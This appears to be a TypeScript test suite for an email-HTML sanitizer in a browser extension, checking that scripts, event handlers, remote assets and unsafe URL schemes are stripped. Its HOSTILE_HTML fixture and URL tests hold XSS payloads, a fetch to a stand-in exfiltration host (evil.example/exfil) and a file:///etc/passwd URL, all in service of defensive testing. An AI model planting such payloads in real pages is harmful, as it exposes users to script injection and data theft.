import test from "node:test";
import assert from "node:assert/strict";
import { JSDOM } from "jsdom";
import {
  EMAIL_ALLOWED_TAGS,
  isSafeExternalUrl,
  renderSafeEmailHtml,
  sanitizeEmailHtml,
  sanitizeHtmlAtCapture,
} from "../src/shared/html-safety.ts";

const dom = new JSDOM("<!doctype html><html><body></body></html>", {
  url: "chrome-extension://testextension/ui/viewer.html",
});
const win = dom.window as unknown as Window;

const HOSTILE_HTML = `
  <div onclick="steal()" style="background:url(https://evil.example/bg.png)">
    Hello <b>friend</b>
  </div>
  <script>window.evil = 1; fetch("https://evil.example/exfil")</script>
  <img src="https://tracker.example/pixel.png" onerror="steal()" alt="x" />
  <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">
  <picture><source srcset="https://tracker.example/2.png"><img src="https://tracker.example/3.png"></picture>
  <video src="https://evil.example/v.mp4" poster="https://evil.example/p.jpg"></video>
  <audio src="https://evil.example/a.mp3"></audio>
  <iframe src="https://evil.example/frame"></iframe>
  <object data="https://evil.example/object"></object>
  <embed src="https://evil.example/embed" />
  <svg onload="steal()"><script>steal()</script><circle r="10"></circle></svg>
  <math><mtext><img src=x onerror="steal()"></mtext></math>
  <form action="https://evil.example/post"><input name="q" value="x"><button>Go</button><textarea></textarea><select><option>x</option></select></form>
  <meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
  <base href="https://evil.example/">
  <link rel="stylesheet" href="https://evil.example/style.css">
  <style>@import url("https://evil.example/import.css"); body { background: url(https://evil.example/x.png); }</style>
  <noscript><img src="https://evil.example/noscript.png"></noscript>
  <template><img src="https://evil.example/template.png"></template>
  <p>
    <a href="javascript:alert(1)" onclick="steal()">bad js link</a>
    <a href="data:text/html,<script>alert(1)</script>">bad data link</a>
    <a href="vbscript:msgbox(1)">bad vb link</a>
    <a href="https://example.com/path?q=1" target="_blank" onmouseover="steal()">good link</a>
    <a href="mailto:help@example.com">mail link</a>
    <a href="tel:+15551234567">tel link</a>
  </p>
  <table><tr><td colspan="2">Cell</td></tr></table>
  <blockquote>Quoted text</blockquote>
  <pre><code>const x = 1;</code></pre>
`;

function parseFragment(html: string): Document {
  return new JSDOM(`<!doctype html><html><body>${html}</body></html>`).window.document;
}

function allElements(doc: Document): Element[] {
  const body = doc.body;
  return Array.from(body.querySelectorAll("*"));
}

test("capture sanitizer removes active content, forms, frames, media and remote assets", () => {
  const clean = sanitizeHtmlAtCapture(HOSTILE_HTML, win);
  const doc = parseFragment(clean);
  const elements = allElements(doc);

  const forbiddenTags = new Set([
    "script", "style", "link", "meta", "base", "iframe", "frame", "frameset", "object", "embed",
    "applet", "form", "input", "button", "textarea", "select", "option", "img", "picture",
    "source", "video", "audio", "canvas", "svg", "math", "template", "noscript",
  ]);
  for (const el of elements) {
    const tag = el.tagName.toLowerCase();
    assert.equal(forbiddenTags.has(tag), false, `forbidden tag survived: ${tag}`);
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      assert.equal(name.startsWith("on"), false, `event handler survived: ${name}`);
      assert.notEqual(name, "style");
      assert.notEqual(name, "src");
      assert.notEqual(name, "srcset");
      assert.notEqual(name, "action");
      assert.notEqual(name, "formaction");
      assert.notEqual(name, "background");
      assert.notEqual(name, "ping");
      assert.notEqual(name, "poster");
      assert.notEqual(name, "srcdoc");
      assert.equal(/javascript:|data:|vbscript:/i.test(attr.value), false, `unsafe URL in ${name}`);
    }
  }

  assert.equal(clean.includes("tracker.example"), false);
  assert.equal(clean.includes("evil.example"), false);
  assert.equal(clean.includes("window.evil"), false);
  assert.equal(clean.includes("[image]"), true);
  assert.equal(clean.includes("[embedded content]"), true);

  // Benign formatting and safe URLs survive capture.
  assert.ok(doc.querySelector("b"));
  assert.ok(doc.querySelector("table td[colspan='2']"));
  assert.ok(doc.querySelector("blockquote"));
  assert.ok(doc.querySelector("pre code"));
  const safeLink = doc.querySelector("a[href='https://example.com/path?q=1']");
  assert.ok(safeLink);
  assert.equal(safeLink?.getAttribute("target"), null);
  assert.equal(safeLink?.getAttribute("onmouseover"), null);
  assert.ok(doc.querySelector("a[href='mailto:help@example.com']"));
  for (const link of Array.from(doc.querySelectorAll("a"))) {
    const href = link.getAttribute("href") ?? "";
    assert.equal(/^(?:javascript|data|vbscript):/i.test(href), false);
  }
});

test("display sanitizer moves safe links to data-link, removes hrefs, and keeps HTML inert", () => {
  const captured = sanitizeHtmlAtCapture(HOSTILE_HTML, win);
  const display = sanitizeEmailHtml(captured, win);
  const doc = parseFragment(display);
  const body = doc.body;

  const allowed = new Set<string>(EMAIL_ALLOWED_TAGS);
  for (const el of allElements(doc)) {
    const tag = el.tagName.toLowerCase();
    assert.equal(allowed.has(tag), true, `unexpected tag at display: ${tag}`);
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      assert.equal(name.startsWith("on"), false, `event handler at display: ${name}`);
      assert.notEqual(name, "href");
      assert.notEqual(name, "target");
      assert.notEqual(name, "style");
      assert.notEqual(name, "src");
    }
  }

  const links = Array.from(doc.querySelectorAll("a"));
  assert.ok(links.length >= 3);
  const byText = new Map(links.map((a) => [a.textContent?.trim() ?? "", a]));
  assert.equal(byText.get("good link")?.getAttribute("data-link"), "https://example.com/path?q=1");
  assert.equal(byText.get("mail link")?.getAttribute("data-link"), "mailto:help@example.com");
  assert.equal(byText.get("tel link")?.getAttribute("data-link"), "tel:+15551234567");
  assert.equal(byText.get("bad js link")?.hasAttribute("data-link"), false);
  assert.equal(byText.get("bad data link")?.hasAttribute("data-link"), false);
  assert.equal(byText.get("bad vb link")?.hasAttribute("data-link"), false);

  assert.ok(body.querySelector("b"));
  assert.ok(body.querySelector("table"));
  assert.equal(display.includes("<img"), false);
  assert.equal(display.includes("tracker.example"), false);
  assert.equal(display.includes("[image]"), true);

  // Running the display sanitizer twice must not create links or change meaning.
  const second = sanitizeEmailHtml(display, win);
  assert.equal(second.includes("href="), false);
  assert.equal(parseFragment(second).querySelectorAll("a[data-link]").length, links.filter((a) => a.hasAttribute("data-link")).length);
});

test("isSafeExternalUrl allows only http(s), mailto, and tel absolute URLs", () => {
  for (const url of [
    "https://example.com/",
    "http://example.com/path?q=1#frag",
    "mailto:help@example.com",
    "tel:+15551234567",
  ]) {
    assert.equal(isSafeExternalUrl(url), true, url);
  }
  for (const url of [
    "",
    "javascript:alert(1)",
    "JavaScript:alert(1)",
    " javascript:alert(1)",
    "java\nscript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:msgbox(1)",
    "file:///etc/passwd",
    "chrome-extension://abc/ui/viewer.html",
    "moz-extension://abc/ui/viewer.html",
    "//example.com/path",
    "/relative/path",
    "https://example.com/" + "a".repeat(5000),
  ]) {
    assert.equal(isSafeExternalUrl(url), false, JSON.stringify(url));
  }
});

test("renderSafeEmailHtml writes sanitized HTML into the sandboxed frame and gates link clicks", () => {
  const frameHost = new JSDOM("<!doctype html><html><body></body></html>", {
    url: "chrome-extension://testextension/ui/viewer.html",
  });
  const frameWin = frameHost.window as unknown as Window;
  const iframe = frameWin.document.createElement("iframe");
  iframe.setAttribute("sandbox", "allow-same-origin");
  frameWin.document.body.appendChild(iframe);

  const opened: string[] = [];
  renderSafeEmailHtml(
    iframe,
    `<p>Hello <a href="https://example.com/safe" target="_blank">safe</a> <a href="javascript:alert(1)">unsafe</a></p><script>parent.pwned = true</script><img src="https://tracker.example/p.png">`,
    {
      cssUrl: "chrome-extension://testextension/ui/email.css",
      onExternalLink: (url) => opened.push(url),
      win: frameWin,
    },
  );

  const frameDoc = iframe.contentDocument;
  assert.ok(frameDoc);
  const html = frameDoc.documentElement.outerHTML;
  assert.equal(html.includes("<script"), false);
  assert.equal(html.includes("<img"), false);
  assert.equal(html.includes("javascript:"), false);
  assert.equal(html.includes("tracker.example"), false);
  const linkEl = frameDoc.querySelector("head link[rel='stylesheet']");
  assert.equal(linkEl?.getAttribute("href"), "chrome-extension://testextension/ui/email.css");

  const safe = frameDoc.querySelector("a[data-link='https://example.com/safe']");
  const unsafe = frameDoc.querySelector("a:not([data-link])");
  assert.ok(safe);
  assert.ok(unsafe);
  assert.equal(safe?.hasAttribute("href"), false);

  const eventCtor = (frameWin as unknown as { MouseEvent: typeof MouseEvent }).MouseEvent;
  safe?.dispatchEvent(new eventCtor("click", { bubbles: true, cancelable: true }));
  assert.deepEqual(opened, ["https://example.com/safe"]);
  unsafe?.dispatchEvent(new eventCtor("click", { bubbles: true, cancelable: true }));
  assert.deepEqual(opened, ["https://example.com/safe"]);

  // Non-extension stylesheet URLs are never embedded.
  renderSafeEmailHtml(iframe, `<p>Second</p>`, {
    cssUrl: "https://evil.example/style.css",
    onExternalLink: () => opened.push("unexpected"),
    win: frameWin,
  });
  assert.equal(iframe.contentDocument?.querySelector("head link"), null);
});

test("capture sanitizer is stable enough to store and display sanitizer handles empty input", () => {
  assert.equal(sanitizeHtmlAtCapture("", win), "");
  assert.equal(sanitizeEmailHtml("", win), "");
  const once = sanitizeHtmlAtCapture("<p>Hello <strong>there</strong></p>", win);
  const twice = sanitizeHtmlAtCapture(once, win);
  assert.equal(twice, once);
  assert.equal(sanitizeEmailHtml("<p>Hello <strong>there</strong></p>", win), "<p>Hello <strong>there</strong></p>");
});
